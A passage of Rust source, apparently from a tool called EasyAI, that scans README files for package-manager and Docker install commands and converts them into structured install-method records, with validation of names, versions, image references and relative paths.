use std::collections::{HashMap, HashSet};

use crate::catalog::{
    method_dedupe_key, ComposeSpec, ContainerBuildSpec, ImageSpec, LanguageSpec, Method,
    MethodKind, MethodSource, MethodWhen, PackageSpec, Uninstall, VersionSource,
};
use crate::github::RepoSummary;

const NPM_PLATFORMS: [&str; 3] = ["linux", "macos", "windows"];
const CONTAINER_RUNTIMES: [&str; 2] = ["docker", "podman"];

#[derive(Debug, Default)]
pub struct ReadmeInference {
    pub methods: Vec<Method>,
    pub warnings: Vec<String>,
}

struct Context<'a> {
    owner: &'a str,
    repo: &'a RepoSummary,
    paths: &'a [String],
    git_ref: &'a str,
}

/// Extracts install methods from README command examples.
///
/// The parser is deliberately conservative: it only maps recognized commands
/// into structured EasyAI methods and never executes README command text.
pub fn infer(
    owner: &str,
    repo: &RepoSummary,
    readme: Option<&str>,
    paths: &[String],
    git_ref: Option<&str>,
) -> ReadmeInference {
    let Some(readme) = readme else {
        return ReadmeInference::default();
    };
    let git_ref = git_ref
        .filter(|value| !value.trim().is_empty())
        .unwrap_or(repo.default_branch.as_str());
    let context = Context {
        owner,
        repo,
        paths,
        git_ref,
    };

    let mut result = ReadmeInference::default();
    let mut seen = HashSet::new();
    for command in command_candidates(readme) {
        if let Some(method) = parse_command(&command, &context, &mut result.warnings) {
            if let Some(key) = method_dedupe_key(&method) {
                if !seen.insert(key) {
                    continue;
                }
            }
            result.methods.push(method);
        }
    }
    result
}

fn warn(warnings: &mut Vec<String>, message: impl Into<String>) {
    let message = message.into();
    if !warnings.iter().any(|existing| existing == &message) {
        warnings.push(message);
    }
}

fn command_candidates(readme: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut in_fence = false;
    let mut block = Vec::new();

    for line in readme.lines() {
        let trimmed = line.trim();
        let is_fence = trimmed.starts_with("```") || trimmed.starts_with("~~~");
        if is_fence {
            if in_fence {
                flush_block(&block, &mut out);
                block.clear();
                in_fence = false;
            } else {
                in_fence = true;
            }
            continue;
        }
        if in_fence {
            block.push(line.to_string());
            continue;
        }
        if trimmed.starts_with('#') {
            continue;
        }
        push_clean_line(trimmed, &mut out);
        extract_inline_code(trimmed, &mut out);
    }
    if in_fence {
        flush_block(&block, &mut out);
    }
    out
}

fn flush_block(block: &[String], out: &mut Vec<String>) {
    let mut pending = String::new();
    for line in block {
        let trimmed_end = line.trim_end();
        if let Some(without_slash) = trimmed_end.strip_suffix('\\') {
            pending.push_str(without_slash);
            pending.push(' ');
            continue;
        }
        if !pending.is_empty() {
            pending.push_str(line);
            push_clean_line(&pending, out);
            pending.clear();
        } else {
            push_clean_line(line, out);
        }
    }
    if !pending.is_empty() {
        push_clean_line(&pending, out);
    }
}

fn push_clean_line(line: &str, out: &mut Vec<String>) {
    let mut cleaned = line.trim();
    if let Some(rest) = cleaned
        .strip_prefix("- ")
        .or_else(|| cleaned.strip_prefix("* "))
        .or_else(|| cleaned.strip_prefix("+ "))
    {
        cleaned = rest.trim();
    }
    for prompt in ["$ ", "> ", "PS> "] {
        if let Some(rest) = cleaned.strip_prefix(prompt) {
            cleaned = rest.trim();
            break;
        }
    }
    if cleaned.is_empty()
        || cleaned.starts_with('#')
        || cleaned.starts_with("//")
        || !looks_like_install_command(cleaned)
    {
        return;
    }
    out.push(cleaned.to_string());
}

fn extract_inline_code(line: &str, out: &mut Vec<String>) {
    for code in line.split('`').skip(1).step_by(2) {
        push_clean_line(code.trim(), out);
    }
}

fn looks_like_install_command(command: &str) -> bool {
    let lower = command.trim().to_ascii_lowercase();
    let words: Vec<&str> = lower.split_whitespace().collect();
    let words = if matches!(words.first().copied(), Some("sudo") | Some("doas")) {
        &words[1..]
    } else {
        &words[..]
    };
    let Some(first) = words.first().copied() else {
        return false;
    };
    match first {
        "npx" | "pipx" | "uvx" | "brew" | "winget" | "scoop" | "choco" | "docker-compose" => true,
        "pip" | "pip3" => words.get(1) == Some(&"install"),
        "npm" => {
            matches!(words.get(1).copied(), Some("install") | Some("i"))
                && words
                    .iter()
                    .any(|word| *word == "-g" || *word == "--global")
        }
        "uv" => words.get(1) == Some(&"tool") && words.get(2) == Some(&"install"),
        "docker" | "podman" => matches!(
            words.get(1).copied(),
            Some("run") | Some("pull") | Some("build") | Some("compose")
        ),
        _ => false,
    }
}

fn shell_words(line: &str) -> Option<Vec<String>> {
    let mut words = Vec::new();
    let mut current = String::new();
    let mut quote = None;
    for ch in line.chars() {
        if let Some(active) = quote {
            if ch == active {
                quote = None;
            } else {
                current.push(ch);
            }
            continue;
        }
        match ch {
            '\'' | '"' => quote = Some(ch),
            '\\' => {
                // Keep escaped characters literal; tokenization is not a shell.
                continue;
            }
            '#' if current.is_empty() => break,
            ';' | '|' | '&' | '<' | '>' => break,
            ch if ch.is_whitespace() => {
                if !current.is_empty() {
                    words.push(std::mem::take(&mut current));
                }
            }
            _ => current.push(ch),
        }
    }
    if quote.is_some() {
        return None;
    }
    if !current.is_empty() {
        words.push(current);
    }
    Some(words)
}

fn parse_command(line: &str, context: &Context<'_>, warnings: &mut Vec<String>) -> Option<Method> {
    let tokens = shell_words(line)?;
    let (elevation, tokens) = strip_privilege(&tokens);
    let first = tokens.first()?.as_str();
    match first {
        "npx" => parse_npx(&tokens[1..], elevation),
        "npm" => parse_npm(&tokens[1..], elevation),
        "pip" | "pip3" if tokens.get(1).map(String::as_str) == Some("install") => {
            parse_python_install(&tokens[2..], "pip", elevation)
        }
        "pipx" if tokens.get(1).map(String::as_str) == Some("install") => {
            parse_python_install(&tokens[2..], "pip", elevation)
        }
        "uv" if tokens.get(1).map(String::as_str) == Some("tool")
            && tokens.get(2).map(String::as_str) == Some("install") =>
        {
            parse_python_install(&tokens[3..], "uv", elevation)
        }
        "uvx" => parse_python_install(&tokens[1..], "uv", elevation),
        "brew" | "winget" | "scoop" | "choco" => {
            parse_package_manager(first, &tokens[1..], elevation)
        }
        "docker" | "podman" => parse_docker(first, &tokens[1..], context, warnings, elevation),
        "docker-compose" => parse_compose(&tokens[1..], context, warnings, elevation),
        _ => None,
    }
}

fn strip_privilege(tokens: &[String]) -> (bool, Vec<String>) {
    if !matches!(
        tokens.first().map(String::as_str),
        Some("sudo") | Some("doas")
    ) {
        return (false, tokens.to_vec());
    }
    let mut index = 1;
    while tokens
        .get(index)
        .is_some_and(|token| token.starts_with('-'))
    {
        index += 1;
    }
    (true, tokens[index..].to_vec())
}

fn base_method(
    id: String,
    kind: MethodKind,
    label: String,
    when: MethodWhen,
    prefer: i32,
    elevation: bool,
    version: VersionSource,
    uninstall: Uninstall,
) -> Method {
    Method {
        id,
        kind,
        label: Some(label),
        when,
        prefer,
        advanced: false,
        elevation,
        version: Some(version),
        service: None,
        manageable: Some(false),
        launch: None,
        uninstall: Some(uninstall),
        size: None,
        source: None,
        image: None,
        container_build: None,
        compose: None,
        package: None,
        language: None,
        script: None,
        universal: None,
        usage: None,
    }
}

fn native_uninstall() -> Uninstall {
    Uninstall {
        keep_paths: Vec::new(),
        remove_paths: Vec::new(),
        command: None,
        native: true,
    }
}

fn version_source(
    kind: &str,
    package: Option<String>,
    image: Option<String>,
    repo: Option<String>,
) -> VersionSource {
    VersionSource {
        kind: kind.to_string(),
        repo,
        command: None,
        package,
        image,
    }
}

fn slug(value: &str) -> String {
    let mut out = String::new();
    let mut last_dash = false;
    for ch in value.chars() {
        if ch.is_ascii_alphanumeric() {
            out.push(ch.to_ascii_lowercase());
            last_dash = false;
        } else if !last_dash && !out.is_empty() {
            out.push('-');
            last_dash = true;
        }
    }
    while out.ends_with('-') {
        out.pop();
    }
    if out.is_empty() {
        "app".to_string()
    } else {
        out
    }
}

fn parse_npx(args: &[String], elevation: bool) -> Option<Method> {
    let mut package = None;
    let mut executable = None;
    let mut package_flag = false;
    let mut index = 0;
    while index < args.len() {
        let arg = &args[index];
        if matches!(arg.as_str(), "-y" | "--yes" | "-q" | "--quiet") {
            index += 1;
            continue;
        }
        if matches!(arg.as_str(), "-p" | "--package") {
            package = args.get(index + 1).cloned();
            package_flag = true;
            index += 2;
            continue;
        }
        if arg.starts_with('-') {
            index += 1;
            continue;
        }
        if package.is_none() {
            package = Some(arg.clone());
        } else if package_flag && executable.is_none() {
            executable = Some(arg.clone());
            break;
        } else {
            break;
        }
        index += 1;
    }
    let package = package?;
    let (name, version) = parse_npm_spec(&package)?;
    let executable = executable
        .filter(|value| valid_command_name(value))
        .unwrap_or_else(|| name.rsplit('/').next().unwrap_or(&name).to_string());
    Some(npm_method(&name, version, &executable, elevation))
}

fn parse_npm(args: &[String], elevation: bool) -> Option<Method> {
    let subcommand = args.first()?.as_str();
    if !matches!(subcommand, "install" | "i") {
        return None;
    }
    if !args.iter().any(|arg| arg == "-g" || arg == "--global") {
        return None;
    }
    let package = first_positional(
        &args[1..],
        &["-g", "--global", "-D", "--save-dev", "-S", "--save"],
        &["--registry", "--prefix", "--cache", "--tag"],
    )?;
    let (name, version) = parse_npm_spec(package)?;
    let executable = name.rsplit('/').next().unwrap_or(&name).to_string();
    Some(npm_method(&name, version, &executable, elevation))
}

fn npm_method(package: &str, version: Option<String>, executable: &str, elevation: bool) -> Method {
    let mut method = base_method(
        format!("readme-npm-{}", slug(package)),
        MethodKind::Language,
        format!("npm · {package}"),
        MethodWhen {
            os: NPM_PLATFORMS.iter().map(|os| os.to_string()).collect(),
            runtime: vec!["npm".to_string()],
            ..Default::default()
        },
        70,
        elevation,
        version_source("npm", Some(package.to_string()), None, None),
        native_uninstall(),
    );
    let executable_path = format!("{{install_dir}}/node_modules/.bin/{executable}");
    method.launch = Some(vec![executable_path.clone()]);
    method.language = Some(LanguageSpec {
        ecosystem: "npm".to_string(),
        package: package.to_string(),
        version,
        index: None,
        extra_index: None,
        manager: Some("npm".to_string()),
        executable: Some(executable_path),
    });
    method
}

fn parse_python_install(args: &[String], manager: &str, elevation: bool) -> Option<Method> {
    let package = first_positional(
        args,
        &["-U", "--upgrade", "--user", "--allow-external", "--pre"],
        &[
            "-r",
            "--requirement",
            "-e",
            "--editable",
            "-i",
            "--index-url",
            "--extra-index-url",
            "-c",
            "--constraint",
            "-f",
            "--find-links",
            "--target",
            "-t",
            "--python",
            "--from",
        ],
    )?;
    let (name, version) = parse_python_spec(package)?;
    let mut method = base_method(
        format!("readme-{}-{}", slug(manager), slug(&name)),
        MethodKind::Language,
        format!("{manager} · {name}"),
        MethodWhen {
            os: vec!["linux".to_string(), "macos".to_string()],
            runtime: vec!["python3".to_string(), "python".to_string()],
            ..Default::default()
        },
        70,
        elevation,
        version_source("python", Some(name.clone()), None, None),
        native_uninstall(),
    );
    method.language = Some(LanguageSpec {
        ecosystem: "python".to_string(),
        package: name,
        version,
        index: None,
        extra_index: None,
        manager: Some(manager.to_string()),
        executable: None,
    });
    Some(method)
}

fn parse_package_manager(manager: &str, args: &[String], elevation: bool) -> Option<Method> {
    if !matches!(
        args.first().map(String::as_str),
        Some("install") | Some("add")
    ) {
        return None;
    }
    if manager == "brew" && args.iter().any(|arg| arg == "--cask") {
        return None;
    }
    let package = if manager == "winget" {
        flag_value(&args[1..], &["--id", "-i"]).or_else(|| {
            first_positional(
                &args[1..],
                &[],
                &["--source", "-s", "--version", "-v", "--scope"],
            )
        })
    } else {
        first_positional(&args[1..], &[], &["--version", "-v"])
    }?;
    if !valid_package_name(package) {
        return None;
    }
    let os = match manager {
        "winget" | "scoop" | "choco" => vec!["windows".to_string()],
        "brew" => vec!["linux".to_string(), "macos".to_string()],
        _ => Vec::new(),
    };
    let mut method = base_method(
        format!("readme-{}-{}", slug(manager), slug(package)),
        MethodKind::PackageManager,
        format!("{manager} · {package}"),
        MethodWhen {
            os,
            manager: vec![manager.to_string()],
            ..Default::default()
        },
        70,
        elevation,
        version_source("package", Some(package.to_string()), None, None),
        native_uninstall(),
    );
    method.package = Some(PackageSpec {
        manager: manager.to_string(),
        package: package.to_string(),
        tap: None,
        version: None,
        executable: None,
    });
    Some(method)
}

fn parse_docker(
    runtime: &str,
    args: &[String],
    context: &Context<'_>,
    warnings: &mut Vec<String>,
    elevation: bool,
) -> Option<Method> {
    let subcommand = args.first()?.as_str();
    match subcommand {
        "run" => parse_docker_run(runtime, &args[1..], elevation, warnings),
        "pull" => parse_docker_pull(runtime, &args[1..], elevation, warnings),
        "build" => parse_docker_build(runtime, &args[1..], context, warnings, elevation),
        "compose" => parse_compose(&args[1..], context, warnings, elevation),
        _ => None,
    }
}

fn container_method(id: String, label: String, image: ImageSpec, elevation: bool) -> Method {
    let mut method = base_method(
        id,
        MethodKind::Container,
        label,
        MethodWhen {
            runtime: CONTAINER_RUNTIMES
                .iter()
                .map(|item| item.to_string())
                .collect(),
            ..Default::default()
        },
        60,
        elevation,
        version_source("image", None, Some(image.image.clone()), None),
        native_uninstall(),
    );
    method.image = Some(image);
    method
}

fn parse_docker_run(
    _runtime: &str,
    args: &[String],
    elevation: bool,
    warnings: &mut Vec<String>,
) -> Option<Method> {
    let mut ports = Vec::new();
    let mut volumes = Vec::new();
    let mut env = HashMap::new();
    let mut gpu = None;
    let mut restart = None;
    let mut image = None;
    let mut index = 0;

    while index < args.len() {
        let arg = &args[index];
        if arg == "--" {
            break;
        }
        if let Some(rest) = arg.strip_prefix("--") {
            let (flag, inline) = match rest.split_once('=') {
                Some((flag, value)) => (flag, Some(value.to_string())),
                None => (rest, None),
            };
            let value = |index: &mut usize, inline: Option<String>| {
                if let Some(value) = inline {
                    Some(value)
                } else {
                    *index += 1;
                    args.get(*index).cloned()
                }
            };
            match flag {
                "publish" => {
                    if let Some(value) = value(&mut index, inline) {
                        if valid_port_mapping(&value) {
                            ports.push(value);
                        }
                    }
                }
                "volume" => {
                    if let Some(value) = value(&mut index, inline) {
                        if valid_volume(&value) {
                            volumes.push(value);
                        }
                    }
                }
                "env" => {
                    if let Some(value) = value(&mut index, inline) {
                        if let Some((key, value)) = value.split_once('=') {
                            if valid_env_key(key) {
                                env.insert(key.to_string(), value.to_string());
                            }
                        }
                    }
                }
                "gpus" => {
                    if let Some(value) = value(&mut index, inline) {
                        gpu = match value.as_str() {
                            "all" | "auto" | "cuda" => Some("auto".to_string()),
                            "none" => None,
                            _ => Some("auto".to_string()),
                        };
                    }
                }
                "restart" => {
                    if let Some(value) = value(&mut index, inline) {
                        if valid_flag_value(&value) {
                            restart = Some(value);
                        }
                    }
                }
                other if long_flag_takes_value(other) => {
                    if inline.is_none() {
                        index += 1;
                    }
                }
                _ => {}
            }
            index += 1;
            continue;
        }
        if arg.starts_with('-') && arg.len() > 1 {
            let short = &arg[1..];
            if short == "p" || short == "v" || short == "e" {
                index += 1;
                if let Some(value) = args.get(index) {
                    match short {
                        "p" if valid_port_mapping(value) => ports.push(value.clone()),
                        "v" if valid_volume(value) => volumes.push(value.clone()),
                        "e" => {
                            if let Some((key, value)) = value.split_once('=') {
                                if valid_env_key(key) {
                                    env.insert(key.to_string(), value.to_string());
                                }
                            }
                        }
                        _ => {}
                    }
                }
            } else if short.starts_with("-p") && short.len() > 2 {
                let value = short[2..].to_string();
                if valid_port_mapping(&value) {
                    ports.push(value);
                }
            } else if matches!(short, "u" | "w" | "m" | "l") {
                index += 1;
            }
            index += 1;
            continue;
        }
        image = Some(arg.clone());
        break;
    }

    let image = image?;
    let (name, tag, digest) = split_image_ref(&image).or_else(|| {
        warn(
            warnings,
            format!("README's docker command uses an unpinned image '{image}'; specify a tag or digest."),
        );
        None
    })?;
    let label = image_ref_label(&name, tag.as_deref(), digest.as_deref());
    let spec = ImageSpec {
        image: name,
        tag,
        digest,
        runtime: Some("auto".to_string()),
        volumes,
        ports,
        env,
        gpu,
        restart,
    };
    Some(container_method(
        format!("readme-container-{}", slug(&label)),
        format!("docker · {label}"),
        spec,
        elevation,
    ))
}

fn parse_docker_pull(
    _runtime: &str,
    args: &[String],
    elevation: bool,
    warnings: &mut Vec<String>,
) -> Option<Method> {
    let image = first_positional(args, &[], &["--platform"])?;
    let (name, tag, digest) = split_image_ref(image).or_else(|| {
        warn(
            warnings,
            format!(
                "README's docker pull uses an unpinned image '{image}'; specify a tag or digest."
            ),
        );
        None
    })?;
    let label = image_ref_label(&name, tag.as_deref(), digest.as_deref());
    let spec = ImageSpec {
        image: name,
        tag,
        digest,
        runtime: Some("auto".to_string()),
        volumes: Vec::new(),
        ports: Vec::new(),
        env: HashMap::new(),
        gpu: None,
        restart: None,
    };
    Some(container_method(
        format!("readme-container-{}", slug(&label)),
        format!("docker · {label}"),
        spec,
        elevation,
    ))
}

fn parse_docker_build(
    _runtime: &str,
    args: &[String],
    context: &Context<'_>,
    warnings: &mut Vec<String>,
    elevation: bool,
) -> Option<Method> {
    let mut target = None;
    let mut dockerfile = None;
    let mut build_args = HashMap::new();
    let mut build_context = None;
    let mut index = 0;
    while index < args.len() {
        let arg = &args[index];
        if let Some(value) = arg.strip_prefix("--build-arg=") {
            if let Some((key, value)) = value.split_once('=') {
                if valid_env_key(key) {
                    build_args.insert(key.to_string(), value.to_string());
                }
            }
            index += 1;
            continue;
        }
        if arg == "--build-arg" {
            if let Some(value) = args.get(index + 1) {
                if let Some((key, value)) = value.split_once('=') {
                    if valid_env_key(key) {
                        build_args.insert(key.to_string(), value.to_string());
                    }
                }
            }
            index += 2;
            continue;
        }
        if arg == "-t" || arg == "--tag" {
            target = args.get(index + 1).cloned();
            index += 2;
            continue;
        }
        if let Some(value) = arg.strip_prefix("--tag=") {
            target = Some(value.to_string());
            index += 1;
            continue;
        }
        if arg == "-f" || arg == "--file" {
            dockerfile = args.get(index + 1).cloned();
            index += 2;
            continue;
        }
        if let Some(value) = arg.strip_prefix("--file=") {
            dockerfile = Some(value.to_string());
            index += 1;
            continue;
        }
        if matches!(
            arg.as_str(),
            "--platform" | "--target" | "--network" | "--progress" | "--secret" | "--ssh"
        ) {
            index += 2;
            continue;
        }
        if arg.starts_with('-') {
            index += 1;
            continue;
        }
        if build_context.is_none() {
            build_context = Some(arg.clone());
        }
        index += 1;
    }

    if context.git_ref.trim().is_empty() {
        warn(
            warnings,
            "README mentions a Dockerfile build, but the repository has no usable git reference.",
        );
        return None;
    }
    let dockerfile = match dockerfile {
        Some(path) => {
            if !safe_relative_path(&path) {
                warn(
                    warnings,
                    format!("Skipped unsafe Dockerfile path '{path}' from README."),
                );
                return None;
            }
            path
        }
        None => match find_path(
            context.paths,
            &["Dockerfile", "docker/Dockerfile", "container/Dockerfile"],
        ) {
            Some(path) => path,
            None if context.paths.is_empty() => "Dockerfile".to_string(),
            None => {
                warn(
                    warnings,
                    "README mentions a Dockerfile build, but no Dockerfile was found in the repository.",
                );
                return None;
            }
        },
    };
    let build_context = build_context.unwrap_or_else(|| ".".to_string());
    if !safe_relative_path(&build_context) {
        warn(
            warnings,
            format!("Skipped unsafe Docker build context '{build_context}' from README."),
        );
        return None;
    }
    let (image, tag, digest) = match target {
        Some(target) => split_image_ref_or_default_tag(&target)?,
        None => (
            format!("easyai-{}", slug(&context.repo.name)),
            Some("local".to_string()),
            None,
        ),
    };
    if digest.is_some() {
        warn(
            warnings,
            "Skipped a Docker build target with a digest; use a local image tag instead.",
        );
        return None;
    }
    let source = MethodSource {
        repo: None,
        asset: HashMap::new(),
        url: None,
        sha256: None,
        git: Some(git_url(context.owner, &context.repo.name)),
        git_ref: Some(context.git_ref.to_string()),
        build: None,
    };
    let label = image_ref_label(&image, tag.as_deref(), digest.as_deref());
    let mut method = container_method(
        "readme-container-build".to_string(),
        format!("docker build · {label}"),
        ImageSpec {
            image: image.clone(),
            tag,
            digest,
            runtime: Some("auto".to_string()),
            volumes: Vec::new(),
            ports: Vec::new(),
            env: HashMap::new(),
            gpu: None,
            restart: None,
        },
        elevation,
    );
    method.version = Some(version_source(
        "git",
        None,
        None,
        Some(format!("{}/{}", context.owner, context.repo.name)),
    ));
    method.source = Some(source);
    method.container_build = Some(ContainerBuildSpec {
        context: build_context,
        dockerfile,
        args: build_args,
    });
    if let Some(uninstall) = &mut method.uninstall {
        uninstall.remove_paths = vec!["{app_dir}".to_string()];
    }
    Some(method)
}

fn parse_compose(
    args: &[String],
    context: &Context<'_>,
    warnings: &mut Vec<String>,
    elevation: bool,
) -> Option<Method> {
    let mut file = None;
    let mut project = None;
    let mut index = 0;
    let mut found_up = false;
    while index < args.len() {
        let arg = &args[index];
        if arg == "up" {
            found_up = true;
            index += 1;
            break;
        }
        if arg == "-f" || arg == "--file" {
            file = args.get(index + 1).cloned();
            index += 2;
            continue;
        }
        if let Some(value) = arg.strip_prefix("--file=") {
            file = Some(value.to_string());
            index += 1;
            continue;
        }
        if arg == "-p" || arg == "--project-name" {
            project = args.get(index + 1).cloned();
            index += 2;
            continue;
        }
        if let Some(value) = arg.strip_prefix("--project-name=") {
            project = Some(value.to_string());
            index += 1;
            continue;
        }
        if arg.starts_with('-') {
            index += 1;
            continue;
        }
        return None;
    }
    if !found_up {
        return None;
    }
    let services: Vec<String> = args[index..]
        .iter()
        .filter(|arg| !arg.starts_with('-') && valid_service_name(arg))
        .cloned()
        .collect();

    if context.git_ref.trim().is_empty() {
        warn(
            warnings,
            "README mentions Docker Compose, but the repository has no usable git reference.",
        );
        return None;
    }
    let file = match file {
        Some(path) => {
            if !safe_relative_path(&path) {
                warn(
                    warnings,
                    format!("Skipped unsafe Compose file path '{path}' from README."),
                );
                return None;
            }
            let path = normalize_relative_path(&path);
            if !context.paths.is_empty() && !context.paths.iter().any(|entry| entry == &path) {
                warn(
                    warnings,
                    format!("README's Compose file '{path}' was not found in the repository."),
                );
                return None;
            }
            path
        }
        None => match find_path(
            context.paths,
            &[
                "compose.yaml",
                "compose.yml",
                "docker-compose.yaml",
                "docker-compose.yml",
            ],
        ) {
            Some(path) => path,
            None if context.paths.is_empty() => "compose.yaml".to_string(),
            None => {
                warn(
                    warnings,
                    "README mentions Docker Compose, but no compose file was found in the repository.",
                );
                return None;
            }
        },
    };
    let source = MethodSource {
        repo: None,
        asset: HashMap::new(),
        url: None,
        sha256: None,
        git: Some(git_url(context.owner, &context.repo.name)),
        git_ref: Some(context.git_ref.to_string()),
        build: None,
    };
    let mut method = base_method(
        format!("readme-compose-{}", slug(&file)),
        MethodKind::Container,
        format!("docker compose · {file}"),
        MethodWhen {
            runtime: CONTAINER_RUNTIMES
                .iter()
                .map(|item| item.to_string())
                .collect(),
            ..Default::default()
        },
        60,
        elevation,
        version_source(
            "git",
            None,
            None,
            Some(format!("{}/{}", context.owner, context.repo.name)),
        ),
        Uninstall {
            keep_paths: Vec::new(),
            remove_paths: vec!["{app_dir}".to_string()],
            command: None,
            native: true,
        },
    );
    method.source = Some(source);
    method.compose = Some(ComposeSpec {
        file,
        services,
        project,
        runtime: Some("auto".to_string()),
    });
    Some(method)
}

fn git_url(owner: &str, repo: &str) -> String {
    format!("https://github.com/{owner}/{repo}.git")
}

fn first_positional<'a>(
    args: &'a [String],
    skip_flags: &[&str],
    value_flags: &[&str],
) -> Option<&'a str> {
    let mut index = 0;
    while index < args.len() {
        let arg = &args[index];
        if skip_flags.contains(&arg.as_str()) {
            index += 1;
            continue;
        }
        if value_flags.contains(&arg.as_str()) {
            index += 2;
            continue;
        }
        if arg.starts_with('-') {
            index += 1;
            continue;
        }
        return Some(arg);
    }
    None
}

fn flag_value<'a>(args: &'a [String], flags: &[&str]) -> Option<&'a str> {
    let mut index = 0;
    while index < args.len() {
        if flags.contains(&args[index].as_str()) {
            return args.get(index + 1).map(String::as_str);
        }
        if let Some((flag, value)) = args[index].split_once('=') {
            if flags.contains(&flag) {
                return Some(value);
            }
        }
        index += 1;
    }
    None
}

fn long_flag_takes_value(flag: &str) -> bool {
    matches!(
        flag,
        "add-host"
            | "cap-add"
            | "cap-drop"
            | "cgroupns"
            | "cidfile"
            | "cpu-period"
            | "cpu-quota"
            | "cpu-shares"
            | "cpus"
            | "cpuset-cpus"
            | "device"
            | "dns"
            | "dns-search"
            | "domainname"
            | "entrypoint"
            | "env-file"
            | "expose"
            | "group-add"
            | "health-cmd"
            | "health-interval"
            | "health-retries"
            | "health-start-period"
            | "health-timeout"
            | "hostname"
            | "ip"
            | "ipc"
            | "label"
            | "link"
            | "log-driver"
            | "log-opt"
            | "mac-address"
            | "memory"
            | "memory-swap"
            | "mount"
            | "name"
            | "network"
            | "network-alias"
            | "pid"
            | "platform"
            | "pull"
            | "runtime"
            | "security-opt"
            | "shm-size"
            | "stop-signal"
            | "stop-timeout"
            | "tmpfs"
            | "ulimit"
            | "user"
            | "userns"
            | "uts"
            | "volume-driver"
            | "volumes-from"
            | "workdir"
    )
}

fn parse_npm_spec(raw: &str) -> Option<(String, Option<String>)> {
    let raw = raw.trim();
    if raw.is_empty()
        || raw.starts_with('-')
        || raw.contains("://")
        || raw.starts_with("github:")
        || raw.contains('$')
    {
        return None;
    }
    let at = if raw.starts_with('@') {
        let slash = raw.find('/')?;
        raw[slash + 1..].find('@').map(|index| slash + 1 + index)
    } else {
        raw.find('@')
    };
    let (name, version) = match at {
        Some(index) => (&raw[..index], Some(&raw[index + 1..])),
        None => (raw, None),
    };
    if !valid_npm_name(name) || version.is_some_and(|value| !valid_version(value)) {
        return None;
    }
    Some((name.to_string(), version.map(str::to_string)))
}

fn parse_python_spec(raw: &str) -> Option<(String, Option<String>)> {
    let raw = raw.trim();
    if raw.is_empty() || raw.starts_with('-') || raw.contains('/') || raw.contains('$') {
        return None;
    }
    let (without_extra, _) = raw
        .split_once('[')
        .map_or((raw, ""), |(left, right)| (left, right));
    let (name, version) = without_extra
        .split_once("==")
        .map_or((without_extra, None), |(name, version)| {
            (name, Some(version))
        });
    if !valid_python_name(name) || version.is_some_and(|value| !valid_version(value)) {
        return None;
    }
    Some((name.to_string(), version.map(str::to_string)))
}

fn split_image_ref(raw: &str) -> Option<(String, Option<String>, Option<String>)> {
    let raw = raw.trim();
    if raw.is_empty() || raw.contains('$') {
        return None;
    }
    if let Some((name, digest)) = raw.split_once('@') {
        if valid_image_name(name) && valid_digest(digest) {
            return Some((name.to_string(), None, Some(digest.to_string())));
        }
        return None;
    }
    let slash = raw.rfind('/');
    let colon = raw.rfind(':');
    let Some(colon) = colon.filter(|colon| slash.is_none_or(|slash| *colon > slash)) else {
        return None;
    };
    let name = &raw[..colon];
    let tag = &raw[colon + 1..];
    if valid_image_name(name) && valid_flag_value(tag) {
        Some((name.to_string(), Some(tag.to_string()), None))
    } else {
        None
    }
}

fn split_image_ref_or_default_tag(raw: &str) -> Option<(String, Option<String>, Option<String>)> {
    if let Some(value) = split_image_ref(raw) {
        return Some(value);
    }
    if valid_image_name(raw) {
        Some((raw.to_string(), Some("latest".to_string()), None))
    } else {
        None
    }
}

fn image_ref_label(image: &str, tag: Option<&str>, digest: Option<&str>) -> String {
    if let Some(digest) = digest {
        format!("{image}@{digest}")
    } else if let Some(tag) = tag {
        format!("{image}:{tag}")
    } else {
        image.to_string()
    }
}

fn valid_npm_name(name: &str) -> bool {
    if name.is_empty() || name.starts_with('.') || name.ends_with('/') {
        return false;
    }
    let body = name.strip_prefix('@').unwrap_or(name);
    if name.starts_with('@') && !body.contains('/') {
        return false;
    }
    name.chars()
        .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '@' | '/' | '.' | '_' | '-'))
}

fn valid_python_name(name: &str) -> bool {
    !name.is_empty()
        && !name.starts_with('.')
        && name
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '.' | '_' | '-'))
}

fn valid_package_name(name: &str) -> bool {
    !name.is_empty()
        && !name.starts_with('-')
        && !name.starts_with('/')
        && !name.contains("..")
        && name
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '.' | '_' | '-' | '/' | '@'))
}

fn valid_image_name(name: &str) -> bool {
    !name.is_empty()
        && !name.starts_with('-')
        && name
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '.' | '_' | '-' | '/' | ':'))
}

fn valid_digest(digest: &str) -> bool {
    digest
        .strip_prefix("sha256:")
        .is_some_and(|value| value.len() == 64 && value.chars().all(|ch| ch.is_ascii_hexdigit()))
}

fn valid_version(value: &str) -> bool {
    !value.is_empty()
        && value
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '.' | '_' | '-' | '+' | '~' | '^'))
}

fn valid_flag_value(value: &str) -> bool {
    !value.is_empty()
        && value.chars().all(|ch| {
            ch.is_ascii_alphanumeric() || matches!(ch, '.' | '_' | '-' | ':' | '/' | '+' | '=')
        })
}

fn valid_port_mapping(value: &str) -> bool {
    !value.is_empty()
        && value
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '.' | ':' | '-' | '/'))
}

fn valid_volume(value: &str) -> bool {
    !value.is_empty()
        && !value.starts_with('-')
        && value
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '.' | '_' | '-' | ':' | '/' | '~'))
}

fn valid_env_key(key: &str) -> bool {
    let mut chars = key.chars();
    chars
        .next()
        .is_some_and(|ch| ch.is_ascii_alphabetic() || ch == '_')
        && chars.all(|ch| ch.is_ascii_alphanumeric() || ch == '_')
}

fn valid_command_name(value: &str) -> bool {
    !value.is_empty()
        && value
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '.' | '_' | '-'))
}

fn valid_service_name(value: &str) -> bool {
    valid_command_name(value)
}

fn safe_relative_path(path: &str) -> bool {
    let path = path.trim();
    !path.is_empty()
        && !path.starts_with('/')
        && !path.contains('\\')
        && !path.split('/').any(|part| part == "..")
}

fn normalize_relative_path(path: &str) -> String {
    let mut value = path.trim();
    while let Some(rest) = value.strip_prefix("./") {
        value = rest;
    }
    value.to_string()
}

fn find_path(paths: &[String], candidates: &[&str]) -> Option<String> {
    for candidate in candidates {
